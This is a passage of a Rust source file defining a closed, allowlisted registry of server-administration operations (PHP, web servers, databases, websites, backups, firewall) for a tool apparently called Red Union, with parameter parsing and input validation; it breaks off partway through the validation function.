//! Closed, strongly typed operation registry for Red Union.
//!
//! Every host mutation—whether executed locally on Master (`local_node`) or
//! remotely on an Agent—must parse into a known `TypedOperation` variant and
//! pass strict parameter validation before reaching `operation-executor`.

use serde::{Deserialize, Serialize};
use thiserror::Error;

/// Errors returned when an operation name or its parameters are rejected.
#[derive(Debug, Error)]
pub enum RegistryError {
    #[error("unknown or disallowed operation: {0}")]
    UnknownOperation(String),

    #[error("invalid operation parameters: {0}")]
    InvalidParameters(String),
}

/// Supported service lifecycle actions via `systemd`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ServiceAction {
    Status,
    Start,
    Stop,
    Reload,
    Restart,
    Enable,
    Disable,
}

impl ServiceAction {
    #[must_use]
    pub const fn as_systemctl_arg(self) -> &'static str {
        match self {
            Self::Status => "status",
            Self::Start => "start",
            Self::Stop => "stop",
            Self::Reload => "reload",
            Self::Restart => "restart",
            Self::Enable => "enable",
            Self::Disable => "disable",
        }
    }
}

/// Supported web server engines in Phase 1.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WebServerEngine {
    Nginx,
    Apache,
}

/// Supported database engines in Phase 1.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DatabaseEngine {
    Mysql,
    Mariadb,
    Postgresql,
}

/// Allowlisted application identifiers for typed configuration operations.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ManagedAppId {
    #[serde(rename = "nginx")]
    Nginx,
    #[serde(rename = "apache2")]
    Apache2,
    #[serde(rename = "php-8.1")]
    Php81,
    #[serde(rename = "php-8.2")]
    Php82,
    #[serde(rename = "php-8.3")]
    Php83,
    #[serde(rename = "php-8.4")]
    Php84,
    #[serde(rename = "mysql-server")]
    MysqlServer,
    #[serde(rename = "mariadb-server")]
    MariadbServer,
    #[serde(rename = "postgresql")]
    Postgresql,
    #[serde(rename = "redis-server")]
    RedisServer,
    #[serde(rename = "memcached")]
    Memcached,
    #[serde(rename = "phpmyadmin")]
    PhpMyAdmin,
}

impl ManagedAppId {
    /// Parses a string identifier into a validated `ManagedAppId`.
    pub fn parse(id: &str) -> Result<Self, RegistryError> {
        match id {
            "nginx" => Ok(Self::Nginx),
            "apache2" => Ok(Self::Apache2),
            "php-8.1" => Ok(Self::Php81),
            "php-8.2" => Ok(Self::Php82),
            "php-8.3" => Ok(Self::Php83),
            "php-8.4" => Ok(Self::Php84),
            "mysql-server" => Ok(Self::MysqlServer),
            "mariadb-server" => Ok(Self::MariadbServer),
            "postgresql" => Ok(Self::Postgresql),
            "phpmyadmin" => Ok(Self::PhpMyAdmin),
            "redis-server" => Ok(Self::RedisServer),
            "memcached" => Ok(Self::Memcached),
            other => Err(RegistryError::InvalidParameters(format!(
                "unsupported or disallowed application id '{other}'"
            ))),
        }
    }

    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Nginx => "nginx",
            Self::Apache2 => "apache2",
            Self::Php81 => "php-8.1",
            Self::Php82 => "php-8.2",
            Self::Php83 => "php-8.3",
            Self::Php84 => "php-8.4",
            Self::MysqlServer => "mysql-server",
            Self::MariadbServer => "mariadb-server",
            Self::Postgresql => "postgresql",
            Self::PhpMyAdmin => "phpmyadmin",
            Self::RedisServer => "redis-server",
            Self::Memcached => "memcached",
        }
    }

    #[must_use]
    pub const fn config_path(self) -> &'static str {
        match self {
            Self::Nginx => "/etc/nginx/nginx.conf",
            Self::Apache2 => "/etc/apache2/apache2.conf",
            Self::Php81 => "/etc/php/8.1/fpm/php.ini",
            Self::Php82 => "/etc/php/8.2/fpm/php.ini",
            Self::Php83 => "/etc/php/8.3/fpm/php.ini",
            Self::Php84 => "/etc/php/8.4/fpm/php.ini",
            Self::MysqlServer => "/etc/mysql/mysql.conf.d/mysqld.cnf",
            Self::MariadbServer => "/etc/mysql/mariadb.conf.d/50-server.cnf",
            Self::Postgresql => "/etc/postgresql/16/main/postgresql.conf",
            Self::PhpMyAdmin => "/etc/phpmyadmin/config.inc.php",
            Self::RedisServer => "/etc/redis/redis.conf",
            Self::Memcached => "/etc/memcached.conf",
        }
    }
}

/// Closed catalog of all allowlisted Phase 1 host operations.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", content = "params", rename_all = "snake_case")]
pub enum TypedOperation {
    PackageInstall {
        manifest_id: String,
    },
    PackageRemove {
        manifest_id: String,
    },
    PackageInspect {
        manifest_id: String,
    },
    PhpInstallVersion {
        version: String,
    },
    PhpManageService {
        version: String,
        action: ServiceAction,
    },
    PhpInstallExtension {
        version: String,
        extension: String,
    },
    PhpUpdateConfig {
        version: String,
        settings: Vec<(String, String)>,
    },
    PhpReadLogs {
        version: String,
        lines: u16,
    },
    PhpPoolUpsert {
        pool_name: String,
        version: String,
        user: String,
        group: String,
        listen_socket: String,
        pm_mode: String,
        max_children: u16,
        start_servers: u16,
        min_spare_servers: u16,
        max_spare_servers: u16,
        max_requests: u32,
    },
    PhpPoolDelete {
        version: String,
        pool_name: String,
    },
    WebServerInstall {
        engine: WebServerEngine,
    },
    WebServerTestConfig {
        engine: WebServerEngine,
    },
    WebServerManageService {
        engine: WebServerEngine,
        action: ServiceAction,
    },
    WebServerEnableServerBlock {
        name: String,
    },
    WebServerDisableServerBlock {
        name: String,
    },
    ApacheVhostEnable {
        name: String,
    },
    ApacheVhostDisable {
        name: String,
    },
    ApacheVhostUpsert {
        name: String,
        server_name: String,
        listen_port: u16,
        document_root: String,
        php_fpm_socket: Option<String>,
    },
    ApacheVhostDelete {
        name: String,
    },
    PhpMyAdminConfigure {
        webserver: WebServerEngine,
        php_version: String,
        bind_mode: String,
        domain: Option<String>,
    },
    PhpMyAdminUninstall,
    DatabaseEngineInstall {
        engine: DatabaseEngine,
    },
    DatabaseEngineManageService {
        engine: DatabaseEngine,
        action: ServiceAction,
    },
    DatabaseCreate {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseDrop {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseUserCreate {
        engine: DatabaseEngine,
        username: String,
        host: String,
        password: String,
        database_name: Option<String>,
    },
    DatabaseUserDrop {
        engine: DatabaseEngine,
        username: String,
        host: String,
    },
    WebsiteProvision {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteSuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteUnsuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteAliasAdd {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteAliasRemove {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteRemove {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteIssueSsl {
        domain: String,
        email: String,
        webserver: WebServerEngine,
    },
    WebsiteRenewSsl {
        domain: String,
    },
    WebsiteHealthCheck {
        domain: String,
        site_slug: String,
    },
    BackupCreate {
        site_slug: String,
        retention_days: u16,
    },
    BackupRestore {
        site_slug: String,
        archive_name: String,
    },
    CronUpsert {
        job_slug: String,
        schedule: String,
        site_slug: String,
        command_kind: String,
    },
    CronRemove {
        job_slug: String,
    },
    GitDeploy {
        site_slug: String,
        repo_url: String,
        branch: String,
        run_composer: bool,
    },
    FirewallAllowPort {
        port: u16,
        protocol: String,
    },
    FirewallDenyPort {
        port: u16,
        protocol: String,
    },
    StorageInspect,
    DockerStatus,
    SiteSetQuota {
        site_slug: String,
        disk_mb: u32,
    },
    SiteToggleWaf {
        domain: String,
        enabled: bool,
    },
    BackupOffsiteSync {
        site_slug: String,
        remote_name: String,
    },
    SftpConfigureUser {
        site_slug: String,
        enabled: bool,
    },
    ApplicationConfigWrite {
        app_id: ManagedAppId,
        content: String,
    },
    ApplicationConfigRestore {
        app_id: ManagedAppId,
        backup_name: String,
    },
    ApplicationConfigValidate {
        app_id: ManagedAppId,
    },
    RedisManageService {
        action: ServiceAction,
    },
    RedisSetPersistence {
        rdb_enabled: bool,
        rdb_save_rules: Vec<String>,
        aof_enabled: bool,
        aof_fsync: String,
    },
    DatabaseGrantPrivileges {
        engine: DatabaseEngine,
        database_name: String,
        username: String,
        privileges: Vec<String>,
    },
    DatabaseRevokePrivileges {
        engine: DatabaseEngine,
        database_name: String,
        username: String,
        privileges: Vec<String>,
    },
    DatabaseUserSetPassword {
        engine: DatabaseEngine,
        username: String,
        password: String,
    },
}

impl TypedOperation {
    /// Canonical dot-separated operation name for auditing and job records.
    #[must_use]
    pub const fn operation_name(&self) -> &'static str {
        match self {
            Self::PackageInstall { .. } => "package.install",
            Self::PackageRemove { .. } => "package.remove",
            Self::PackageInspect { .. } => "package.inspect",
            Self::PhpInstallVersion { .. } => "php.install_version",
            Self::PhpManageService { .. } => "php.manage_service",
            Self::PhpInstallExtension { .. } => "php.install_extension",
            Self::PhpUpdateConfig { .. } => "php.update_config",
            Self::PhpReadLogs { .. } => "php.read_logs",
            Self::PhpPoolUpsert { .. } => "php.pool_upsert",
            Self::PhpPoolDelete { .. } => "php.pool_delete",
            Self::WebServerInstall { .. } => "webserver.install",
            Self::WebServerTestConfig { .. } => "webserver.test_config",
            Self::WebServerManageService { .. } => "webserver.manage_service",
            Self::WebServerEnableServerBlock { .. } => "webserver.enable_server_block",
            Self::WebServerDisableServerBlock { .. } => "webserver.disable_server_block",
            Self::ApacheVhostEnable { .. } => "apache.vhost_enable",
            Self::ApacheVhostDisable { .. } => "apache.vhost_disable",
            Self::ApacheVhostUpsert { .. } => "apache.vhost_upsert",
            Self::ApacheVhostDelete { .. } => "apache.vhost_delete",
            Self::PhpMyAdminConfigure { .. } => "phpmyadmin.configure",
            Self::PhpMyAdminUninstall => "phpmyadmin.uninstall",
            Self::DatabaseEngineInstall { .. } => "database.install_engine",
            Self::DatabaseEngineManageService { .. } => "database.manage_service",
            Self::DatabaseCreate { .. } => "database.create",
            Self::DatabaseDrop { .. } => "database.drop",
            Self::DatabaseUserCreate { .. } => "database.user_create",
            Self::DatabaseUserDrop { .. } => "database.user_drop",
            Self::WebsiteProvision { .. } => "website.provision",
            Self::WebsiteSuspend { .. } => "website.suspend",
            Self::WebsiteUnsuspend { .. } => "website.unsuspend",
            Self::WebsiteAliasAdd { .. } => "website.alias_add",
            Self::WebsiteAliasRemove { .. } => "website.alias_remove",
            Self::WebsiteRemove { .. } => "website.remove",
            Self::WebsiteIssueSsl { .. } => "website.issue_ssl",
            Self::WebsiteRenewSsl { .. } => "website.renew_ssl",
            Self::WebsiteHealthCheck { .. } => "website.health_check",
            Self::BackupCreate { .. } => "backup.create",
            Self::BackupRestore { .. } => "backup.restore",
            Self::CronUpsert { .. } => "cron.upsert",
            Self::CronRemove { .. } => "cron.remove",
            Self::GitDeploy { .. } => "git.deploy",
            Self::FirewallAllowPort { .. } => "firewall.allow_port",
            Self::FirewallDenyPort { .. } => "firewall.deny_port",
            Self::StorageInspect => "storage.inspect",
            Self::DockerStatus => "docker.status",
            Self::SiteSetQuota { .. } => "website.set_quota",
            Self::SiteToggleWaf { .. } => "website.toggle_waf",
            Self::BackupOffsiteSync { .. } => "backup.offsite_sync",
            Self::SftpConfigureUser { .. } => "sftp.configure_user",
            Self::ApplicationConfigWrite { .. } => "application.config_write",
            Self::ApplicationConfigRestore { .. } => "application.config_restore",
            Self::ApplicationConfigValidate { .. } => "application.config_validate",
            Self::RedisManageService { .. } => "redis.manage_service",
            Self::RedisSetPersistence { .. } => "redis.set_persistence",
            Self::DatabaseGrantPrivileges { .. } => "database.grant_privileges",
            Self::DatabaseRevokePrivileges { .. } => "database.revoke_privileges",
            Self::DatabaseUserSetPassword { .. } => "database.user_set_password",
        }
    }

    /// Parses an operation name + JSON parameter object into a validated `TypedOperation`.
    pub fn parse_and_validate(
        operation: &str,
        params: &serde_json::Value,
    ) -> Result<Self, RegistryError> {
        let parsed: Self = match operation {
            "package.install" => Self::PackageInstall {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "package.remove" => Self::PackageRemove {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "package.inspect" => Self::PackageInspect {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "php.install_version" => Self::PhpInstallVersion {
                version: req_str(params, "version")?,
            },
            "php.manage_service" => {
                Self::PhpManageService {
                    version: req_str(params, "version")?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "php.install_extension" => Self::PhpInstallExtension {
                version: req_str(params, "version")?,
                extension: req_str(params, "extension")?,
            },
            "php.update_config" => {
                let version = req_str(params, "version")?;
                let obj = params
                    .get("settings")
                    .and_then(|v| v.as_object())
                    .ok_or_else(|| {
                        RegistryError::InvalidParameters("missing object 'settings'".into())
                    })?;
                let mut settings = Vec::with_capacity(obj.len());
                for (k, v) in obj {
                    let val = v
                        .as_str()
                        .map(str::to_string)
                        .unwrap_or_else(|| v.to_string());
                    settings.push((k.clone(), val));
                }
                Self::PhpUpdateConfig { version, settings }
            }
            "php.read_logs" => Self::PhpReadLogs {
                version: req_str(params, "version")?,
                lines: params.get("lines").and_then(|v| v.as_u64()).unwrap_or(100) as u16,
            },
            "php.pool_upsert" => Self::PhpPoolUpsert {
                pool_name: req_str(params, "pool_name")?,
                version: req_str(params, "version")?,
                user: req_str(params, "user")?,
                group: req_str(params, "group")?,
                listen_socket: req_str(params, "listen_socket")?,
                pm_mode: req_str(params, "pm_mode")?,
                max_children: params
                    .get("max_children")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(10) as u16,
                start_servers: params
                    .get("start_servers")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(2) as u16,
                min_spare_servers: params
                    .get("min_spare_servers")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(1) as u16,
                max_spare_servers: params
                    .get("max_spare_servers")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(4) as u16,
                max_requests: params
                    .get("max_requests")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(500) as u32,
            },
            "php.pool_delete" => Self::PhpPoolDelete {
                version: req_str(params, "version")?,
                pool_name: req_str(params, "pool_name")?,
            },
            "webserver.install" => Self::WebServerInstall {
                engine: req_engine(params)?,
            },
            "webserver.test_config" => Self::WebServerTestConfig {
                engine: req_engine(params)?,
            },
            "webserver.manage_service" => {
                Self::WebServerManageService {
                    engine: req_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "webserver.enable_server_block" => Self::WebServerEnableServerBlock {
                name: req_str(params, "name")?,
            },
            "webserver.disable_server_block" => Self::WebServerDisableServerBlock {
                name: req_str(params, "name")?,
            },
            "apache.vhost_enable" => Self::ApacheVhostEnable {
                name: req_str(params, "name")?,
            },
            "apache.vhost_disable" => Self::ApacheVhostDisable {
                name: req_str(params, "name")?,
            },
            "apache.vhost_upsert" => Self::ApacheVhostUpsert {
                name: req_str(params, "name")?,
                server_name: req_str(params, "server_name")?,
                listen_port: params
                    .get("listen_port")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(80) as u16,
                document_root: req_str(params, "document_root")?,
                php_fpm_socket: params
                    .get("php_fpm_socket")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            },
            "apache.vhost_delete" => Self::ApacheVhostDelete {
                name: req_str(params, "name")?,
            },
            "phpmyadmin.configure" => Self::PhpMyAdminConfigure {
                webserver: req_engine(params)?,
                php_version: req_str(params, "php_version")?,
                bind_mode: req_str(params, "bind_mode")?,
                domain: params
                    .get("domain")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            },
            "phpmyadmin.uninstall" => Self::PhpMyAdminUninstall,
            "database.install_engine" => Self::DatabaseEngineInstall {
                engine: req_db_engine(params)?,
            },
            "database.manage_service" => {
                Self::DatabaseEngineManageService {
                    engine: req_db_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "database.create" => Self::DatabaseCreate {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
            },
            "database.drop" => Self::DatabaseDrop {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
            },
            "database.user_create" => Self::DatabaseUserCreate {
                engine: req_db_engine(params)?,
                username: req_str(params, "username")?,
                host: params
                    .get("host")
                    .and_then(|v| v.as_str())
                    .unwrap_or("localhost")
                    .to_string(),
                password: req_str(params, "password")?,
                database_name: params
                    .get("database_name")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            },
            "database.user_drop" => Self::DatabaseUserDrop {
                engine: req_db_engine(params)?,
                username: req_str(params, "username")?,
                host: params
                    .get("host")
                    .and_then(|v| v.as_str())
                    .unwrap_or("localhost")
                    .to_string(),
            },
            "website.suspend" => Self::WebsiteSuspend {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "website.unsuspend" => Self::WebsiteUnsuspend {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "website.alias_add" => Self::WebsiteAliasAdd {
                site_slug: req_str(params, "site_slug")?,
                alias_domain: req_str(params, "alias_domain")?,
            },
            "website.alias_remove" => Self::WebsiteAliasRemove {
                site_slug: req_str(params, "site_slug")?,
                alias_domain: req_str(params, "alias_domain")?,
            },
            "website.provision" => Self::WebsiteProvision {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                php_version: params
                    .get("php_version")
                    .and_then(|v| v.as_str())
                    .filter(|s| !s.is_empty())
                    .map(str::to_string),
            },
            "website.remove" => Self::WebsiteRemove {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                php_version: params
                    .get("php_version")
                    .and_then(|v| v.as_str())
                    .filter(|s| !s.is_empty())
                    .map(str::to_string),
            },
            "website.issue_ssl" => Self::WebsiteIssueSsl {
                domain: req_str(params, "domain")?,
                email: req_str(params, "email")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
            },
            "website.renew_ssl" => Self::WebsiteRenewSsl {
                domain: req_str(params, "domain")?,
            },
            "website.health_check" => Self::WebsiteHealthCheck {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "backup.create" => Self::BackupCreate {
                site_slug: req_str(params, "site_slug")?,
                retention_days: params
                    .get("retention_days")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(7) as u16,
            },
            "backup.restore" => Self::BackupRestore {
                site_slug: req_str(params, "site_slug")?,
                archive_name: req_str(params, "archive_name")?,
            },
            "cron.upsert" => Self::CronUpsert {
                job_slug: req_str(params, "job_slug")?,
                schedule: req_str(params, "schedule")?,
                site_slug: req_str(params, "site_slug")?,
                command_kind: req_str(params, "command_kind")?,
            },
            "cron.remove" => Self::CronRemove {
                job_slug: req_str(params, "job_slug")?,
            },
            "git.deploy" => Self::GitDeploy {
                site_slug: req_str(params, "site_slug")?,
                repo_url: req_str(params, "repo_url")?,
                branch: params
                    .get("branch")
                    .and_then(|v| v.as_str())
                    .unwrap_or("main")
                    .to_string(),
                run_composer: params
                    .get("run_composer")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false),
            },
            "firewall.allow_port" => Self::FirewallAllowPort {
                port: params
                    .get("port")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing port".into()))?
                    as u16,
                protocol: params
                    .get("protocol")
                    .and_then(|v| v.as_str())
                    .unwrap_or("tcp")
                    .to_string(),
            },
            "firewall.deny_port" => Self::FirewallDenyPort {
                port: params
                    .get("port")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing port".into()))?
                    as u16,
                protocol: params
                    .get("protocol")
                    .and_then(|v| v.as_str())
                    .unwrap_or("tcp")
                    .to_string(),
            },
            "storage.inspect" => Self::StorageInspect,
            "docker.status" => Self::DockerStatus,
            "website.set_quota" => Self::SiteSetQuota {
                site_slug: req_str(params, "site_slug")?,
                disk_mb: params
                    .get("disk_mb")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing disk_mb".into()))?
                    as u32,
            },
            "website.toggle_waf" => Self::SiteToggleWaf {
                domain: req_str(params, "domain")?,
                enabled: params
                    .get("enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true),
            },
            "backup.offsite_sync" => Self::BackupOffsiteSync {
                site_slug: req_str(params, "site_slug")?,
                remote_name: req_str(params, "remote_name")?,
            },
            "sftp.configure_user" => Self::SftpConfigureUser {
                site_slug: req_str(params, "site_slug")?,
                enabled: params
                    .get("enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true),
            },
            "application.config_write" => Self::ApplicationConfigWrite {
                app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
                content: req_str(params, "content")?,
            },
            "application.config_restore" => Self::ApplicationConfigRestore {
                app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
                backup_name: req_str(params, "backup_name")?,
            },
            "application.config_validate" => Self::ApplicationConfigValidate {
                app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
            },
            "redis.manage_service" => Self::RedisManageService {
                action: serde_json::from_value(params.get("action").cloned().ok_or_else(|| {
                    RegistryError::InvalidParameters("missing field 'action'".into())
                })?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
            },
            "redis.set_persistence" => Self::RedisSetPersistence {
                rdb_enabled: params
                    .get("rdb_enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true),
                rdb_save_rules: params
                    .get("rdb_save_rules")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|x| x.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default(),
                aof_enabled: params
                    .get("aof_enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false),
                aof_fsync: params
                    .get("aof_fsync")
                    .and_then(|v| v.as_str())
                    .unwrap_or("everysec")
                    .to_string(),
            },
            "database.grant_privileges" => Self::DatabaseGrantPrivileges {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
                username: req_str(params, "username")?,
                privileges: params
                    .get("privileges")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|x| x.as_str().map(|s| s.trim().to_uppercase()))
                            .collect()
                    })
                    .unwrap_or_default(),
            },
            "database.revoke_privileges" => Self::DatabaseRevokePrivileges {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
                username: req_str(params, "username")?,
                privileges: params
                    .get("privileges")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|x| x.as_str().map(|s| s.trim().to_uppercase()))
                            .collect()
                    })
                    .unwrap_or_default(),
            },
            "database.user_set_password" => Self::DatabaseUserSetPassword {
                engine: req_db_engine(params)?,
                username: req_str(params, "username")?,
                password: req_str(params, "password")?,
            },
            other => return Err(RegistryError::UnknownOperation(other.to_string())),
        };

        parsed.validate()?;
        Ok(parsed)
    }

    /// Enforces strict syntactic and allowlist invariants on all fields.
    pub fn validate(&self) -> Result<(), RegistryError> {
        match self {
            Self::PackageInstall { manifest_id }
            | Self::PackageRemove { manifest_id }
            | Self::PackageInspect { manifest_id } => validate_slug(manifest_id, "manifest_id"),
            Self::PhpInstallVersion { version } | Self::PhpManageService { version, .. } => {
                validate_php_version(version)
            }
            Self::PhpInstallExtension { version, extension } => {
                validate_php_version(version)?;
                validate_slug(extension, "extension")
            }
            Self::PhpUpdateConfig { version, settings } => {
                validate_php_version(version)?;
                if settings.is_empty() {
                    return Err(RegistryError::InvalidParameters(
                        "settings must not be empty".into(),
                    ));
                }
                for (k, v) in settings {
                    if !matches!(
                        k.as_str(),
                        "max_execution_time"
                            | "memory_limit"
                            | "post_max_size"
                            | "upload_max_filesize"
                            | "display_errors"
                            | "date.timezone"
                            | "disable_functions"
                            | "session.save_handler"
                            | "session.save_path"
                    ) {
                        return Err(RegistryError::InvalidParameters(format!(
                            "disallowed php.ini key '{k}'"
                        )));
                    }
                    if v.contains('\n') || v.contains('\r') || v.contains('\0') {
                        return Err(RegistryError::InvalidParameters(
                            "php.ini value contains control characters".into(),
                        ));
                    }
                }
                Ok(())
            }
            Self::PhpReadLogs { version, .. } => validate_php_version(version),
            Self::PhpPoolUpsert {
                pool_name,
                version,
                user,
                group,
                listen_socket,
                pm_mode,
                max_children,
                min_spare_servers,
                max_spare_servers,
                ..
            } => {
                validate_slug(pool_name, "pool_name")?;
                validate_php_version(version)?;
                validate_slug(user, "user")?;
                validate_slug(group, "group")?;
                if user == "root" || group == "root" {
                    return Err(RegistryError::InvalidParameters(
                        "PHP-FPM pool must not run as root".into(),
                    ));
                }
                if listen_socket.contains("..")
                    || listen_socket.contains('\0')
                    || !listen_socket.starts_with("/run/php/")
                    || !listen_socket.ends_with(".sock")
                {
                    return Err(RegistryError::InvalidParameters(
                        "listen_socket must be a .sock path inside /run/php/".into(),
                    ));
                }
                if !matches!(pm_mode.as_str(), "dynamic" | "static" | "ondemand") {
                    return Err(RegistryError::InvalidParameters(
                        "pm_mode must be dynamic, static, or ondemand".into(),
                    ));
                }
                if *max_children == 0
                    || min_spare_servers > max_spare_servers
                    || max_spare_servers > max_children
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid PHP-FPM process manager bounds".into(),
                    ));
                }
                Ok(())
            }
            Self::PhpPoolDelete { version, pool_name } => {
                validate_php_version(version)?;
                validate_slug(pool_name, "pool_name")
            }
            Self::WebServerInstall { .. }
            | Self::WebServerTestConfig { .. }
            | Self::WebServerManageService { .. }
            | Self::DatabaseEngineInstall { .. }
            | Self::DatabaseEngineManageService { .. } => Ok(()),
            Self::WebServerEnableServerBlock { name }
            | Self::WebServerDisableServerBlock { name }
            | Self::ApacheVhostEnable { name }
            | Self::ApacheVhostDisable { name }
            | Self::ApacheVhostDelete { name } => validate_slug(name, "name"),
            Self::ApacheVhostUpsert {
                name,
                server_name,
                listen_port,
                document_root,
                ..
            } => {
                validate_slug(name, "name")?;
                if server_name.is_empty()
                    || server_name.contains('\0')
                    || server_name.contains('\n')
                    || server_name.contains(' ')
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid ServerName".into(),
                    ));
                }
                if *listen_port == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "listen_port must be 1..=65535".into(),
                    ));
                }
                if document_root.contains("..")
                    || document_root.contains('\0')
                    || !document_root.starts_with("/var/www/")
                {
                    return Err(RegistryError::InvalidParameters(
                        "document_root must be inside /var/www/".into(),
                    ));
                }
                Ok(())
            }
            Self::PhpMyAdminConfigure {
                php_version,
                bind_mode,
                domain,
                ..
            } => {
                validate_php_version(php_version)?;
                if !matches!(bind_mode.as_str(), "loopback" | "https") {
                    return Err(RegistryError::InvalidParameters(
                        "bind_mode must be 'loopback' or 'https'".into(),
                    ));
                }
                if bind_mode == "https" {
                    let dom = domain.as_deref().unwrap_or("");
                    if dom.is_empty()
                        || dom.contains("..")
                        || dom.contains('\0')
                        || dom.contains(' ')
                    {
                        return Err(RegistryError::InvalidParameters(
                            "valid domain is required when bind_mode is 'https'".into(),
                        ));
                    }
                }
                Ok(())
            }
            Self::PhpMyAdminUninstall => Ok(()),
            Self::DatabaseCreate { database_name, .. }
            | Self::DatabaseDrop { database_name, .. } => {
                validate_db_identifier(database_name, "database_name")
            }
            Self::DatabaseUserCreate {
                username,
                host,
                password,
                database_name,
                ..
            } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)?;
                if password.len() < 8 || password.len() > 128 {
                    return Err(RegistryError::InvalidParameters(
                        "password length must be 8..=128 characters".into(),
                    ));
                }
                if let Some(db) = database_name {
                    validate_db_identifier(db, "database_name")?;
                }
                Ok(())
            }
            Self::DatabaseUserDrop { username, host, .. } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)
            }
            Self::WebsiteProvision {
                domain,
                site_slug,
                php_version,
                ..
            }
            | Self::WebsiteRemove {
                domain,
                site_slug,
                php_version,
                ..
            } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                if let Some(ver) = php_version {
                    validate_php_version(ver)?;
                }
                Ok(())
            }
            Self::WebsiteSuspend { domain, site_slug }
            | Self::WebsiteUnsuspend { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                Ok(())
            }
            Self::WebsiteAliasAdd {
                site_slug,
                alias_domain,
            }
            | Self::WebsiteAliasRemove {
                site_slug,
                alias_domain,
            } => {
                validate_site_slug(site_slug)?;
                validate_domain_name(alias_domain)?;
                Ok(())
            }
            Self::WebsiteIssueSsl { domain, email, .. } => {
                validate_domain_name(domain)?;
                validate_email(email)
            }
